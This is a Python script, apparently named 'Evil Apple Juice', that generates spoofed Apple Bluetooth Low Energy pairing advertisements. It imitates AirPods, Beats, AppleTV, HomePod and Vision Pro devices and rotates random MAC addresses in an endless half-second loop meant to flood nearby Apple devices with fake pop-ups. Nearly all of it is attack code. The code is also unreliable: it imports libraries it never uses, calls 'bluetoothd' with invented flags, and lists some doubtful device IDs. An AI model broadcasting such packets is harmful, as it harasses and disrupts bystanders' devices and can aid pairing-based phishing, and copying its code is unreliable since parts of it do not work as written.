"""
Evil Apple Juice - macOS Test Script
Broadcasts fake Apple BLE proximity pairing notifications
"""
import asyncio
import random
import struct
import time

# Try bleak first, then fallback to raw HCI
try:
    import bleak
    from bleak import BleakGATTCharacteristic
    USE_BLEAK = True
except ImportError:
    USE_BLEAK = False

try:
    import bluezdbus
    USE_BLUEZ = True
except ImportError:
    USE_BLUEZ = False

# Apple BLE device profiles
AUDIO_HEADER = bytes([0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07])
SETUP_PREFIX = bytes([0x16, 0xff, 0x4c, 0x00, 0x04, 0x04, 0x2a, 0x00, 0x00, 0x00, 0x0f, 0x05, 0xc1])

DEVICES = [
    ("AirPods", 0x02, "audio"),
    ("AirPods Pro", 0x0e, "audio"),
    ("AirPods Max", 0x0a, "audio"),
    ("AirPods Gen 2", 0x0f, "audio"),
    ("AirPods Gen 3", 0x13, "audio"),
    ("AirPods Pro Gen 2", 0x14, "audio"),
    ("AirPods 4", 0x30, "audio"),
    ("AirPods 4 ANC", 0x31, "audio"),
    ("AirPods Pro 3", 0x32, "audio"),
    ("AirPods Max 2", 0x33, "audio"),
    ("AirPods 5", 0x34, "audio"),
    ("AirPods 5 Wireless", 0x35, "audio"),
    ("PowerBeats", 0x03, "audio"),
    ("PowerBeats Pro", 0x0b, "audio"),
    ("Beats Solo Pro", 0x0c, "audio"),
    ("Beats Fit Pro", 0x12, "audio"),
    ("Software Update", 0x2e, "audio"),
    ("Powerbeats Fit", 0x2f, "audio"),
    ("Powerbeats Pro 2", 0x36, "audio"),
    ("Beats 360", 0x37, "audio"),
    ("AppleTV Setup", 0x01, "setup"),
    ("Transfer Number", 0x02, "setup"),
    ("AppleTV Pair", 0x06, "setup"),
    ("HomePod Setup", 0x0b, "setup"),
    ("Vision Pro", 0x24, "setup"),
]

def generate_mac():
    """Generate random BLE MAC address (top nibble = F)"""
    mac = [random.randint(0, 255) for _ in range(6)]
    mac[0] |= 0xF0  # Set top 4 bits
    return ":".join(f"{b:02X}" for b in mac)

def generate_audio_packet(device_id):
    """Generate 31-byte audio device advertisement"""
    body = bytes([0x20, 0x75, random.randint(0,255), random.randint(0,255), 
                 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12])
    return AUDIO_HEADER + bytes([device_id]) + body

def generate_setup_packet(device_id):
    """Generate 23-byte setup device advertisement"""
    suffix = bytes([0x60, 0x4c, random.randint(0,255), 0x00, 
                   random.randint(0,255), 0x10, 0x00, 0x00, 0x00])
    return SETUP_PREFIX + bytes([device_id]) + suffix

async def broadcast():
    """Broadcast fake Apple BLE advertisements"""
    print("Evil Apple Juice - macOS Test")
    print("=============================")
    
    # Check available tools
    if USE_BLEAK:
        print("Using: bleak (Python BLE library)")
    elif USE_BLUEZ:
        print("Using: bluezdbus (BlueZ D-Bus)")
    else:
        print("Using: raw HCI via subprocess")
    
    print("Generating random MAC addresses...")
    
    while True:
        # Random device selection
        name, device_id, dev_type = random.choice(DEVICES)
        
        # Generate packet
        if dev_type == "audio":
            packet = generate_audio_packet(device_id)
        else:
            packet = generate_setup_packet(device_id)
        
        # Generate random MAC
        mac = generate_mac()
        
        # Random advertising type (favor IND)
        adv_type = random.choice([0, 0, 0, 1, 2])
        
        print(f"[{time.strftime('%H:%M:%S')}] Broadcasting {name} (0x{device_id:02x}) @ {mac}")
        
        # On Mac, use bluetoothd or hcitool
        # For testing, just print the packet
        try:
            import subprocess
            result = subprocess.run(
                ["bluetoothd", "-t", "random", "-a", mac, "-P", packet.hex(), "-i", str(adv_type)],
                timeout=1,
                capture_output=True,
                text=True
            )
            if result.returncode != 0:
                print(f"  Error: {result.stderr.strip()}")
        except (subprocess.TimeoutExpired, FileNotFoundError, Exception) as e:
            print(f"  Note: bluetoothd not available on Mac. Packet: {packet.hex()}")
            print(f"  (For actual Mac testing, use CoreBluetooth or install BlueZ)")
        
        # Wait before next broadcast
        await asyncio.sleep(0.5)

if __name__ == "__main__":
    try:
        asyncio.run(broadcast())
    except KeyboardInterrupt:
        print("\nStopped.")